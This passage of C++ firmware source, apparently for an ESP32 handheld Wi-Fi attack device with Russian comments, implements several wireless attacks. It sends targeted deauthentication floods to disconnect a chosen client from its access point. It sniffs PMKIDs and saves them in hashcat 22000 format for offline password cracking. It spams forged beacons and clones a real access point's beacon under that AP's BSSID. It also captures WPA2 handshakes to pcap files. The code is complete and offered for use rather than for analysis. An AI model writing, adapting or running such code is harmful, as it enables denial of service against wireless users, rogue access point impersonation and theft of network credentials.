// Data-кадр: addr1=получатель, addr2=отправитель. Кадры, где addr1==BSSID AP,
// дают адрес станции в addr2 (FromDS=1). Дедуп по MAC, rssi свежий.
struct StaInfo { uint8_t mac[6]; int8_t rssi; uint32_t seen; };
static StaInfo s_stas[16];
static int s_staN = 0;
static uint8_t s_staTarget[6];

static void IRAM_ATTR staRxCb(void* buf, wifi_promiscuous_pkt_type_t type) {
  if (type != WIFI_PKT_DATA) return;
  wifi_promiscuous_pkt_t* p = (wifi_promiscuous_pkt_t*)buf;
  const uint8_t* f = p->payload;
  if (p->rx_ctrl.sig_len < 26) return;
  if (memcmp(f + 4, s_staTarget, 6) != 0) return; // addr1 = AP → кадр от станции
  int i = 0;
  for (; i < s_staN; i++) if (memcmp(s_stas[i].mac, f + 10, 6) == 0) break;
  if (i == s_staN) {
    if (s_staN >= 16) return;
    memcpy(s_stas[i].mac, f + 10, 6);
    s_staN++;
  }
  s_stas[i].rssi = p->rx_ctrl.rssi;
  s_stas[i].seen = millis();
}

// Список станций: карточка по образцу wfApListUi (одна запись, MAC целиком
// font2 = 136 px, влезает). Возвращает индекс или -1.
static int wfStaListUi(const char* title, const char* hint, bool clickExit) {
  int sel = 0, drawn = -1;
  for (;;) {
    if (drawn != sel) {           // полный экран только при смене выбора
      gfxClearScreen();
      tft.setTextFont(1);
      tft.setTextColor(TFT_CYAN);
      tft.setCursor(0, 0);
      if (s_staN == 0) tft.printf("%s  0/0", title);
      else tft.printf("%s  %d/%d", title, sel + 1, s_staN);
      gfxIcon(IC_TARGETSTA, (160 - 32) / 2, 10, 2, TFT_CYAN);
      if (s_staN == 0) {
        tft.setTextColor(TFT_SILVER);
        tft.setCursor(0, 44);
        tft.print("no stations");
      } else {
        StaInfo& st = s_stas[sel];
        tft.setTextFont(2);
        tft.setTextColor(TFT_YELLOW);
        char m[20];
        snprintf(m, sizeof m, "%02X:%02X:%02X:%02X:%02X:%02X",
                 st.mac[0], st.mac[1], st.mac[2], st.mac[3], st.mac[4], st.mac[5]);
        tft.setCursor((160 - tft.textWidth(m)) / 2, 44);
        tft.print(m);
        tft.setTextFont(1);
        tft.setTextColor(TFT_WHITE);
        tft.setCursor((160 - tft.textWidth("rssi")) / 2, 62);
        tft.printf("rssi %d", st.rssi);
      }
      tft.setTextFont(1);
      tft.setTextColor(TFT_SILVER);
      tft.setCursor(0, 72);
      tft.print(hint);
      drawn = sel;
    }
    int d = enc.ticks();
    int ev = enc.poll();
    if (s_staN > 0 && d) sel = ((sel + d) % s_staN + s_staN) % s_staN;
    if (ev == 2) return -1;
    if (ev == 1 && (clickExit || s_staN == 0)) return -1;
    if (ev == 1) return sel;
    delay(20);
  }
}

static void wfStaCollect(int sec) {
  esp_wifi_set_promiscuous_rx_cb(staRxCb);
  esp_wifi_set_promiscuous(true);
  wfBeginBusy();
  uint32_t t0 = millis();
  while (wfBusy && !wfStopRequested() && millis() - t0 < (uint32_t)sec * 1000) {
    wfSpamPrintf("sta=%d long=stop", s_staN);
    delay(20);
  }
  esp_wifi_set_promiscuous(false);
  wfEndBusy();
}

// ---------- 6c. Targeted deauth: AP -> станция -> удар по паре ----------
static void wfDeauthTargetSta() {
  gfxHeader("DEAUTH STA");
  gfxNote("scan...");
  wfScanList(true);
  int ai = wfApListUi("DEAUTH STA: AP", "turn=sel click=run long=back", false);
  if (ai < 0) return;
  ApInfo& a = s_aps[ai];
  memcpy(s_staTarget, a.bssid, 6);
  s_staN = 0;
  gfxHeader("DEAUTH STA: COLLECT");
  gfxRow(true, "%-15s c%02d", a.ssid, a.ch);
  gfxNote("listen 10s for stations");
  wfApOnCh(a.ch);          // слушаем на канале AP (promisc hop не нужен)
  esp_wifi_set_channel(a.ch, WIFI_SECOND_CHAN_NONE);
  wfStaCollect(10);
  int si = wfStaListUi("DEAUTH STA: PICK", "turn=sel click=run long=back", false);
  if (si < 0) return;
  gfxHeader("DEAUTH STA: RUN");
  gfxRow(true, "to %02X:%02X:%02X:%02X:%02X:%02X", s_stas[si].mac[0], s_stas[si].mac[1],
         s_stas[si].mac[2], s_stas[si].mac[3], s_stas[si].mac[4], s_stas[si].mac[5]);
  gfxNote("long=stop");
  wfApOnCh(a.ch);
  buildDeauthTo(a.bssid, s_stas[si].mac);
  wfBeginBusy();
  long sent = 0;
  while (wfBusy && !wfStopRequested()) {
    for (int k = 0; k < 32; k++) {
      if (injectFrame(s_deauthFrame, 26)) sent++;
      delay(2);
    }
    wfSpamPrintf("sent=%ld", sent);
  }
  wfApOff();
  wfEndBusy();
  logf("[deauth-sta] ap='%s' sent=%ld", a.ssid, sent);
}

// ---------- 6d. PMKID-сниффер → hashcat -m 22000 ----------
// PMKID = WPA2-PSK vendor element (WPA OUI 00-0F-AC, type 4) внутри EAPOL
// Key-Info msg1. Ищем самодетектом паттерна DD 14 00 0F AC 04 (а не
// фиксированным смещением) → устойчиво к QoS/заголовкам. Строка 22000:
// SSID*:<BSSID>:<STA>:<PMKID> (hex uppercase). STA = addr1 msg1: PMKID
// привязан к паре (AP,STA) — подстановка чужого MAC ломает хеш.
#define PMK_MAX 8
static uint8_t s_pmkSeen[PMK_MAX][12]; // пара (BSSID,STA): PMKID привязан к паре
static int s_pmkN = 0;

static void IRAM_ATTR pmkidRxCb(void* buf, wifi_promiscuous_pkt_type_t type) {
  if (type != WIFI_PKT_DATA) return;
  wifi_promiscuous_pkt_t* p = (wifi_promiscuous_pkt_t*)buf;
  const uint8_t* f = p->payload;
  int len = p->rx_ctrl.sig_len;
  if (len < 26) return;
  uint8_t fc = f[0];
  int hlen = ((fc & 0x80) ? 26 : 24);          // +QoS
  if (len < hlen + 14 + 4) return;
  if (!(f[hlen + 6] == 0x88 && f[hlen + 7] == 0x8E)) return; // EtherType на hlen+6
  // паттерн vendor-элемента PMKID в хвосте кадра
  int found = -1;
  for (int i = hlen + 12; i + 6 <= len; i++)
    if (f[i] == 0xDD && f[i + 1] == 0x14 && f[i + 2] == 0x00 &&
        f[i + 3] == 0x0F && f[i + 4] == 0xAC && f[i + 5] == 0x04) { found = i; break; }
  if (found < 0) return;
  if (len < found + 6 + 16) return;
  uint8_t w = (s_hsW + 1) % HS_Q_LEN;
  if (w == s_hsR) return;
  uint16_t n = len > HS_MAXLEN ? HS_MAXLEN : len;
  memcpy((void*)s_hsQ[s_hsW].data, f, n);
  memcpy((void*)s_hsQ[s_hsW].bssid, f + 10, 6); // addr2 = AP (FromDS: M1)
  s_hsQ[s_hsW].len = n;
  s_hsQ[s_hsW].ms = millis();
  s_hsW = w;
}

// Экранирование SSID для 22000: печатаемые как есть, ':' '*' '\' и прочие -> \xNN
static void pmkidEscSsid(const char* in, char* out, int outn) {
  int o = 0;
  for (const char* c = in; *c && o < outn - 6; c++) {
    unsigned char ch = (unsigned char)*c;
    if (ch == ':' || ch == '*' || ch == '\\')
      o += snprintf(out + o, outn - o, "\\%c", ch);
    else if (ch >= 0x20 && ch < 0x7F)
      out[o++] = (char)ch;
    else
      o += snprintf(out + o, outn - o, "\\x%02X", ch);
  }
  out[o] = 0;
}

static void wfPmkidSniff() {
  gfxHeader("PMKID SNIFF");
  gfxNote("pre-scan (ssid names)...");
  int cached = wfScanList(true);
  if (!sdBeginWork()) { gfxNote("SD mount FAIL"); return; }
  File f = SD.open("/handshakes/pmkid.22000", FILE_APPEND);
  if (!f) { sdEndWork(); gfxNote("open FAIL"); return; }
  gfxRow(cached > 0, "nets cached=%d", cached);
  gfxNote("promisc ch1-13 long=stop");
  s_hsW = s_hsR = 0; s_pmkN = 0;
  memset(s_pmkSeen, 0, sizeof s_pmkSeen);
  esp_wifi_set_promiscuous_rx_cb(pmkidRxCb);
  esp_wifi_set_promiscuous(true);
  wfBeginBusy();
  long total = 0, saved = 0;
  uint8_t ch = 1;
  uint32_t chAt = 0;
  while (wfBusy && !wfStopRequested()) {
    if (millis() - chAt >= 300) {
      esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
      ch = ch % 13 + 1;
      chAt = millis();
    }
    while (s_hsR != s_hsW) {
      HsPkt pk;
      memcpy(&pk, (const void*)&s_hsQ[s_hsR], sizeof pk);
      s_hsR = (s_hsR + 1) % HS_Q_LEN;
      // смещение PMKID-элемента в сохранённом кадре
      int pos = -1;
      for (int i = 14; i + 6 <= pk.len; i++)
        if (pk.data[i] == 0xDD && pk.data[i + 1] == 0x14 && pk.data[i + 2] == 0x00 &&
            pk.data[i + 3] == 0x0F && pk.data[i + 4] == 0xAC && pk.data[i + 5] == 0x04) { pos = i; break; }
      if (pos < 0 || pk.len < pos + 22) { total++; continue; }
      const uint8_t* bssid = pk.data + 10;  // addr2 = AP
      const uint8_t* sta   = pk.data + 4;   // addr1 = станция (SPA)
      static const uint8_t bcast[6] = { 0xFF,0xFF,0xFF,0xFF,0xFF,0xFF };
      if (memcmp(sta, bcast, 6) == 0) { total++; continue; }
      // дедуп по паре (AP,STA): PMKID привязан к паре, у каждой станции свой
      bool dup = false;
      for (int i = 0; i < s_pmkN; i++)
        if (memcmp(s_pmkSeen[i], bssid, 6) == 0 &&
            memcmp(s_pmkSeen[i] + 6, sta, 6) == 0) { dup = true; break; }
      if (dup) { total++; continue; }
      if (s_pmkN >= PMK_MAX) { total++; continue; }
      memcpy(s_pmkSeen[s_pmkN], bssid, 6);
      memcpy(s_pmkSeen[s_pmkN] + 6, sta, 6);
      s_pmkN++;
      char ssid[64]; strcpy(ssid, "?");
      for (int a = 0; a < s_apN; a++)
        if (memcmp(s_aps[a].bssid, bssid, 6) == 0) { strcpy(ssid, s_aps[a].ssid); break; }
      char esc[128]; pmkidEscSsid(ssid, esc, sizeof esc);
      char line[256];
      snprintf(line, sizeof line, "%s*:", esc);
      int o = strlen(line);
      for (int k = 0; k < 6; k++) o += snprintf(line + o, sizeof line - o, "%02X", bssid[k]);
      line[o++] = ':';
      for (int k = 0; k < 6; k++) o += snprintf(line + o, sizeof line - o, "%02X", sta[k]);
      line[o++] = ':';
      const uint8_t* pm = pk.data + pos + 6;
      for (int k = 0; k < 16; k++) o += snprintf(line + o, sizeof line - o, "%02X", pm[k]);
      line[o++] = '\n';
      f.write((const uint8_t*)line, o);
      f.flush();
      saved++;
      logf("[pmkid] %s", line);
      total++;
    }
    wfSpamPrintf("pmkid=%ld pk=%ld ch%d", saved, total, ch);
    delay(2);
  }
  esp_wifi_set_promiscuous(false);
  f.close();
  s_pmkN = 0; s_hsW = s_hsR = 0;
  sdEndWork();
  wfEndBusy();
  gfxNote("STOP: /handshakes/pmkid.22000");
  logf("[pmkid] stopped saved=%ld pk=%ld", saved, total);
}

// ---------- 6e. PMKID VIEW: просмотр /handshakes/pmkid.22000 на экране ----------
// Формат строки: SSID*:<BSSID 12hex>:<STA 12hex>:<PMKID 32hex>. Разделитель
// SSID — '*'; двоеточия внутри SSID экранированы (\x3a), поэтому первый '*'
// однозначно граница.
#define PMKV_MAX 12
struct PmkEntry { char ssid[34]; char ap[18]; char sta[18]; char pmk[33]; };
static PmkEntry s_pmkv[PMKV_MAX];
static int s_pmkvN = 0;

static int pmkvLoad() {
  s_pmkvN = 0;
  if (!sdBeginWork()) return -1;
  File f = SD.open("/handshakes/pmkid.22000", FILE_READ);
  if (!f) { sdEndWork(); return -1; }
  char ln[200];
  int li = 0, ch;
  while ((ch = f.read()) >= 0) {
    if (ch == '\n' || li == 199) {
      ln[li] = 0;
      if (li > 4 && s_pmkvN < PMKV_MAX) {
        char* sep = strstr(ln, "*:");          // граница SSID
        if (sep && sep - ln < 33 && strlen(sep) >= 12 + 1 + 12 + 1 + 8) {
          PmkEntry& e = s_pmkv[s_pmkvN];
          memcpy(e.ssid, ln, sep - ln); e.ssid[sep - ln] = 0;
          char* p = sep + 2;
          memcpy(e.ap, p, 12); e.ap[12] = 0; p += 13;
          memcpy(e.sta, p, 12); e.sta[12] = 0; p += 13;
          int k = 0;
          while (p[k] && k < 32) k++;
          memcpy(e.pmk, p, k); e.pmk[k] = 0;
          s_pmkvN++;
        }
      }
      li = 0;
    } else if (li < 199) ln[li++] = (char)ch;
  }
  f.close();
  sdEndWork();
  return s_pmkvN;
}

static void wfPmkidView() {
  gfxHeader("PMKID VIEW");
  gfxNote("reading file...");
  int n = pmkvLoad();
  int sel = 0, drawn = -1;
  for (;;) {
    if (drawn != sel) {
      gfxClearScreen();
      tft.setTextFont(1);
      tft.setTextColor(TFT_CYAN);
      tft.setCursor(0, 0);
      tft.printf("PMKID  %d/%d", n > 0 ? sel + 1 : 0, n < 0 ? 0 : n);
      gfxIcon(IC_KEY, (160 - 32) / 2, 8, 2, TFT_CYAN);
      if (n <= 0) {
        tft.setTextColor(TFT_SILVER);
        tft.setCursor(0, 44);
        tft.print(n == 0 ? "file is empty" : "no pmkid.22000");
      } else {
        PmkEntry& e = s_pmkv[sel];
        tft.setTextFont(2);
        tft.setTextColor(TFT_YELLOW);
        char ss[21]; snprintf(ss, sizeof ss, "%s", e.ssid);
        int w = tft.textWidth(ss);
        tft.setCursor(w > 160 ? 0 : (160 - w) / 2, 42);
        tft.print(ss);
        tft.setTextFont(1);
        tft.setTextColor(TFT_WHITE);
        char d[40];
        snprintf(d, sizeof d, "%c%c:%c%c:%c%c..> %c%c:%c%c:%c%c..",
                 e.ap[0], e.ap[1], e.ap[2], e.ap[3], e.ap[4], e.ap[5],
                 e.sta[0], e.sta[1], e.sta[2], e.sta[3], e.sta[4], e.sta[5]);
        tft.setCursor((160 - tft.textWidth(d)) / 2, 58);
        tft.print(d);
        char pk[22]; snprintf(pk, sizeof pk, "%.16s...", e.pmk);
        tft.setCursor((160 - tft.textWidth(pk)) / 2, 66);
        tft.print(pk);
      }
      tft.setTextFont(1);
      tft.setTextColor(TFT_SILVER);
      tft.setCursor(0, 72);
      tft.print("click=exit  long=exit");
      drawn = sel;
    }
    int d = enc.ticks();
    int ev = enc.poll();
    if (n > 0 && d) sel = ((sel + d) % n + n) % n;
    if (ev) return;
    delay(20);
  }
}

// ---------- 7. Beacon Spam / AP Clone ----------
// Beacon: fc 0x80 (mgmt/subtype 8). 24 B заголовок + 12 B fixed (timestamp,
// interval, caps) + теги SSID/rates/RSN. Инъекция на WIFI_IF_AP с
// en_sys_ctrl=false: addr2 НЕ подменяется ядром → BSSID поддельный (урок
// Marauder: на AP-интерфейсе системный контроль переписывает src-MAC).
// Канал инжекции — через wfApOnCh (перезапуск AP), как в deauth.
static uint8_t s_beacon[BEACON_MAX];
static int s_beaconLen = 0;

static void buildBeacon(const char* ssid, const uint8_t* bssid, bool wpa) {
  memset(s_beacon, 0, sizeof s_beacon);
  s_beacon[0] = 0x80; s_beacon[1] = 0x00;              // Beacon
  memset(s_beacon + 4, 0xFF, 6);                        // addr1 broadcast
  memcpy(s_beacon + 10, bssid, 6);                      // addr2 src = BSSID
  memcpy(s_beacon + 16, bssid, 6);                      // addr3 = BSSID
  // Timestamp (octets 24-31, LE): микросекунды TSF. Нулевой timestamp во
  // всех beacon — станции считают станцию нерабочей и не отображают её.
  uint32_t us = micros();
  memcpy(s_beacon + 24, &us, 4);                        // младшие 32 бита
  s_beacon[28] = (uint8_t)(millis() / 1000);            // старшие — грубо, моно
  s_beacon[32] = 0x64; s_beacon[33] = 0x00;             // interval 100 TU
  s_beacon[34] = 0x11; s_beacon[35] = 0x04;             // caps: ESS+short slot+RSN
  int i = 36;
  uint8_t sl = (uint8_t)strlen(ssid); if (sl > 32) sl = 32;
  s_beacon[i++] = 0x00; s_beacon[i++] = sl;
  memcpy(s_beacon + i, ssid, sl); i += sl;
  s_beacon[i++] = 0x01; s_beacon[i++] = 8;              // supported rates
  static const uint8_t rates[8] = { 0x82,0x84,0x8b,0x96,0x0c,0x12,0x18,0x24 };
  memcpy(s_beacon + i, rates, 8); i += 8;
  if (wpa) { // RSN IE: WPA2-PSK/CCMP — beacon выглядит как реальный WPA2 AP
    static const uint8_t rsn[22] = { 0x30,20, 0x01,0x00,
      0x00,0x0F,0xAC,0x04, 0x01,0x00, 0x00,0x0F,0xAC,0x04,
      0x01,0x00, 0x00,0x0F,0xAC,0x02, 0x00,0x00 };
    memcpy(s_beacon + i, rsn, 22); i += 22;
  }
  s_beaconLen = i;
}

static const char* const SPAM_SSIDS[] = {
  "Free Wi-Fi", "PrettyFBI Van 12", "iPhone 15", "TP-Link_5G", "Xfinity WiFi",
  "FBI Surveillance Van", "Starlink", "Guest Network", "SpamBeacon", "TellMyWiFiLoveMe",
};

static void beaconSpamCore(int mode) { // 0 = случайные SSID, 1 = клон из scan-списка
  gfxHeader(mode ? "BEACON SPAM LIST" : "BEACON SPAM RANDOM");
  if (!wfOk) { gfxNote("wifi fail"); return; }
  int n = 0;
  if (mode == 1) {
    gfxNote("scan...");
    n = wfScanList(true);
    gfxRow(n > 0, "scan n=%d", n);
    if (n <= 0) return;
  }
  int sn = (int)(sizeof(SPAM_SSIDS) / sizeof(SPAM_SSIDS[0]));
  gfxNote("long=stop");
  wfBeginBusy();
  long sent = 0;
  int i = 0;
  uint8_t bssid[6];
  while (wfBusy && !wfStopRequested()) {
    const char* ssid; int ch;
    if (mode == 1) {
      ApInfo& a = s_aps[i % n];
      ssid = a.ssid; ch = a.ch;
      memcpy(bssid, a.bssid, 6);
    } else {
      ssid = SPAM_SSIDS[i % sn];
      ch = i % 13 + 1;
      for (int k = 0; k < 6; k++) bssid[k] = (uint8_t)((i * 53 + k * 197 + 13) & 0xFE);
      bssid[0] |= 0x02; // locally administered, unicast
    }
    wfApOnCh(ch);
    buildBeacon(ssid, bssid, true);
    for (int k = 0; k < 8 && wfBusy && !wfStopRequested(); k++) {
      if (injectFrame(s_beacon, s_beaconLen)) sent++;
      delay(2);
    }
    wfSpamPrintf("#%d '%.10s' c%d s=%ld", i, ssid, ch, sent);
    i++;
  }
  wfApOff();
  wfEndBusy();
  logf("[beacon] mode=%d sent=%ld", mode, sent);
}
static void wfBeaconSpamRandom() { beaconSpamCore(0); }
static void wfBeaconSpamList()   { beaconSpamCore(1); }

// AP Clone: beacon от имени выбранной точки (её BSSID/SSID/канал).
static void wfApClone() {
  gfxHeader("AP CLONE");
  gfxNote("scan...");
  wfScanList(true);
  int idx = wfApListUi("AP CLONE", "turn=sel click=run long=back", false);
  if (idx < 0) return;
  ApInfo& a = s_aps[idx];
  gfxHeader("AP CLONE");
  gfxRow(true, "%-15s c%02d", a.ssid, a.ch);
  gfxNote("long=stop");
  wfApOnCh(a.ch);
  buildBeacon(a.ssid, a.bssid, true);
  wfBeginBusy();
  long sent = 0;
  while (wfBusy && !wfStopRequested()) {
    for (int k = 0; k < 16 && wfBusy && !wfStopRequested(); k++) {
      if (injectFrame(s_beacon, s_beaconLen)) sent++;
      delay(2);
    }
    wfSpamPrintf("clone sent=%ld", sent);
  }
  wfApOff();
  wfEndBusy();
  logf("[clone] '%s' sent=%ld", a.ssid, sent);
}

// ---------- 5. Сниффер EAPOL (4-way handshake) → SD ----------
// Кадры EAPOL пишутся в /handshakes/<SSID>_<bssid>.pcap. SSID берётся из
// кэша wfScanList() ДО включения promisc: скан внутри promisc невозможен
// (WIFI_SCAN_FAILED) — имя цели в имени файла решается из pre-scan.
static void IRAM_ATTR hsRxCb(void* buf, wifi_promiscuous_pkt_type_t type) {
  wifi_promiscuous_pkt_t* p = (wifi_promiscuous_pkt_t*)buf;
  int len = p->rx_ctrl.sig_len;
  const uint8_t* f = p->payload;
  if (len < 26) return;
  uint8_t fc = f[0];
  bool isData = (fc & 0x0C) == 0x08;
  if (!isData) return;
  const uint8_t* bssid = f + 16; // addr3 = BSSID при ToDS и FromDS. addr2 (f+10)
                                 // на ToDS (M2/M4 от станции) = MAC станции:
                                 // на нём handshake резался на два файла.
  int hlen = ((fc & 0x80) ? 26 : 24); // +QoS
  if (len < hlen + 14 + 4) return;
  // EtherType по RFC1042: LLC(AA AA 03)+SNAP OUI(00 00 00) = 8 байт от начала
  // payload, EtherType на hlen+6 (24+6=30 — совпадает с Marauder payload[30]).
  if (f[hlen + 6] == 0x88 && f[hlen + 7] == 0x8E) { // ethertype EAPOL
    uint8_t w = (s_hsW + 1) % HS_Q_LEN;
    if (w != s_hsR) {
      uint16_t n = len > HS_MAXLEN ? HS_MAXLEN : len;
      memcpy((void*)s_hsQ[s_hsW].data, f, n);
      memcpy((void*)s_hsQ[s_hsW].bssid, bssid, 6);
      s_hsQ[s_hsW].len = n;
      s_hsQ[s_hsW].ms = millis();
      s_hsW = w;
    }
  }
}

static int hsFindOrCreate(const uint8_t* bssid) {
  for (int i = 0; i < s_hsCount; i++)
    if (memcmp(s_hsBssid[i], bssid, 6) == 0) return i;
  if (s_hsCount >= HS_MAX_FILES) return -1;
  int i = s_hsCount;
  memcpy(s_hsBssid[i], bssid, 6);
  char ssid[33]; strcpy(ssid, "?");
  for (int a = 0; a < s_apN; a++)
    if (memcmp(s_aps[a].bssid, bssid, 6) == 0) { strcpy(ssid, s_aps[a].ssid); break; }
  for (char* c = ssid; *c; c++)
    if (!(isalnum((unsigned char)*c) || *c == '_' || *c == '-')) *c = '_';
  char path[80];
  snprintf(path, sizeof path, "/handshakes/%s_%02X%02X%02X%02X%02X%02X.pcap",
           ssid, bssid[0], bssid[1], bssid[2], bssid[3], bssid[4], bssid[5]);
  File f = SD.open(path, FILE_APPEND);
  if (!f) return -1;
  if (f.size() == 0) hsWritePcapHeader(f);
  s_hsFile[i] = f;
  s_hsCount++;
  logf("[hs] file %s", path);
  return i;
}

static void wfHandshakeSniff() {
  gfxHeader("WIFI HSNIFF");
  gfxNote("pre-scan (ssid names)...");
  int cached = wfScanList(true);
  if (!sdBeginWork()) { gfxNote("SD mount FAIL"); return; }
  gfxRow(cached > 0, "nets cached=%d", cached);
  gfxNote("promisc ch1-13 long=stop");
  esp_wifi_set_promiscuous_rx_cb(hsRxCb);
  esp_wifi_set_promiscuous(true);
  wfBeginBusy();
  long total = 0;
  uint8_t ch = 1;
  uint32_t chAt = 0;
  while (wfBusy && !wfStopRequested()) {
    if (millis() - chAt >= 300) {
      esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
      ch = ch % 13 + 1;
      chAt = millis();
    }
    while (s_hsR != s_hsW) {
      HsPkt pk;
      memcpy(&pk, (const void*)&s_hsQ[s_hsR], sizeof pk);
      s_hsR = (s_hsR + 1) % HS_Q_LEN;
      int i = hsFindOrCreate(pk.bssid);
      if (i >= 0 && s_hsFile[i]) {
        hsWritePcapRec(s_hsFile[i], pk.ms, pk.data, pk.len);
        s_hsFile[i].flush();
      }
      total++;
    }
    wfSpamPrintf("eapol=%ld nets=%d ch%d", total, s_hsCount, ch);
    delay(2);
  }
  esp_wifi_set_promiscuous(false);
  for (int i = 0; i < s_hsCount; i++) if (s_hsFile[i]) { s_hsFile[i].close(); s_hsFile[i] = File(); }
  s_hsCount = 0; s_hsW = s_hsR = 0;
  sdEndWork();
  wfEndBusy();
  gfxNote("STOP: files on /handshakes");
  logf("[hs] stopped eapol=%ld", total);
}
